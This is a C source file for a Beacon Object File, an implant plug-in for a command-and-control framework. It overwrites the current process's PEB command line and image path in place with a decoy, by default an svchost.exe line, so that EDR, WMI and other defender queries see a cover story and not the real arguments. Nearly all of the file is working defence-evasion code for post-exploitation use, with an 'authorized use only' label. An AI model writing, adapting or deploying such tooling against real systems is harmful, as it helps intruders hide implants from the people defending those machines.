/* argv-scrub.c — Sprint 3 argv/command-line scrubbing BOF.
 *
 * After the loader has spawned the implant (or a child process) the true
 * command line lingers in the PEB's RTL_USER_PROCESS_PARAMETERS. Defenders and
 * EDR read it via NtQueryInformationProcess(ProcessCommandLineInformation) or
 * WMI Win32_Process.CommandLine. This BOF overwrites the *current* process's
 * PEB command line (and, optionally, the image path) in place with a benign
 * decoy so those reads return the cover story instead of the real arguments.
 *
 * Technique (x64, Windows):
 *   - Read the PEB from GS:[0x60] (TEB->ProcessEnvironmentBlock).
 *   - PEB->ProcessParameters (0x20) -> RTL_USER_PROCESS_PARAMETERS.
 *   - Overwrite the CommandLine UNICODE_STRING buffer (0x70) in place: write
 *     the decoy widechars up to the existing MaximumLength, zero the tail, and
 *     shrink Length. We never grow the buffer, so no allocation is touched.
 *
 * Args (packed by the operator via BeaconData): <str decoyCommandLine>
 * If no arg is supplied a default benign line is used.
 *
 * REST-GAP (documented, README.md): the Linux /proc/self/cmdline equivalent is
 * not implemented — the COFF loader targets Windows and the ELF loader does not
 * hand a BOF the address of the host's argv/environ block, so scrubbing it
 * safely from inside a BOF is out of scope here. Also unchanged: the kernel's
 * EPROCESS SeAuditProcessCreationInfo copy captured at CreateProcess time (an
 * in-process write cannot reach it) — see README.md.
 *
 * AUTHORIZED USE ONLY.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* Read the PEB base without importing anything: TEB is at GS:[0], and
 * TEB->ProcessEnvironmentBlock sits at GS:[0x60] on x64. */
static PVOID current_peb(void) {
    PVOID peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    return peb;
}

static u64 ascii_len(const char *s) {
    u64 n = 0;
    while (s[n]) n++;
    return n;
}

/* Overwrite a UNICODE_STRING in place with the ASCII decoy widened to UTF-16.
 * Never writes past MaximumLength; zero-pads the remainder; adjusts Length. */
static void scrub_unicode(UNICODE_STRING *us, const char *decoy) {
    if (us == 0 || us->Buffer == 0 || us->MaximumLength < 2) return;

    u64 cap = (u64)(us->MaximumLength / 2); /* widechars incl. room for NUL */
    u64 want = ascii_len(decoy);
    if (want > cap - 1) want = cap - 1;     /* leave space for the terminator */

    u64 i = 0;
    for (; i < want; i++) us->Buffer[i] = (WCHAR)(u8)decoy[i];
    for (; i < cap; i++) us->Buffer[i] = 0; /* wipe the original tail entirely */

    us->Length = (USHORT)(want * 2);
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    int dLen = 0;
    char *decoy = BeaconDataExtract(&parser, &dLen);
    if (decoy == 0 || dLen <= 0) {
        /* benign, unremarkable default cover story */
        decoy = "C:\\Windows\\System32\\svchost.exe -k netsvcs -p";
    }

    PVOID peb = current_peb();
    if (peb == 0) {
        BeaconPrintf(CALLBACK_ERROR, "argv-scrub: PEB unavailable");
        return;
    }

    PVOID params = *(PVOID *)((u8 *)peb + PEB_PROCESS_PARAMETERS_OFF);
    if (params == 0) {
        BeaconPrintf(CALLBACK_ERROR, "argv-scrub: ProcessParameters null");
        return;
    }

    UNICODE_STRING *cmd = (UNICODE_STRING *)((u8 *)params + RTLUPP_COMMANDLINE_OFF);
    UNICODE_STRING *img = (UNICODE_STRING *)((u8 *)params + RTLUPP_IMAGEPATHNAME_OFF);

    scrub_unicode(cmd, decoy);
    /* Also mask ImagePathName so WMI/ETW image-name reads line up with the
     * decoy. Reuse the same string — a mismatched pair is itself an IOC. */
    scrub_unicode(img, decoy);

    BeaconPrintf(CALLBACK_OUTPUT, "argv-scrub: PEB command line overwritten (%d bytes decoy)",
                 cmd->Length);
}

#else
/* Linux /proc/self/cmdline scrubbing is a documented rest-gap (README.md). */
void go(char *args, int len) { (void)args; (void)len; }
#endif
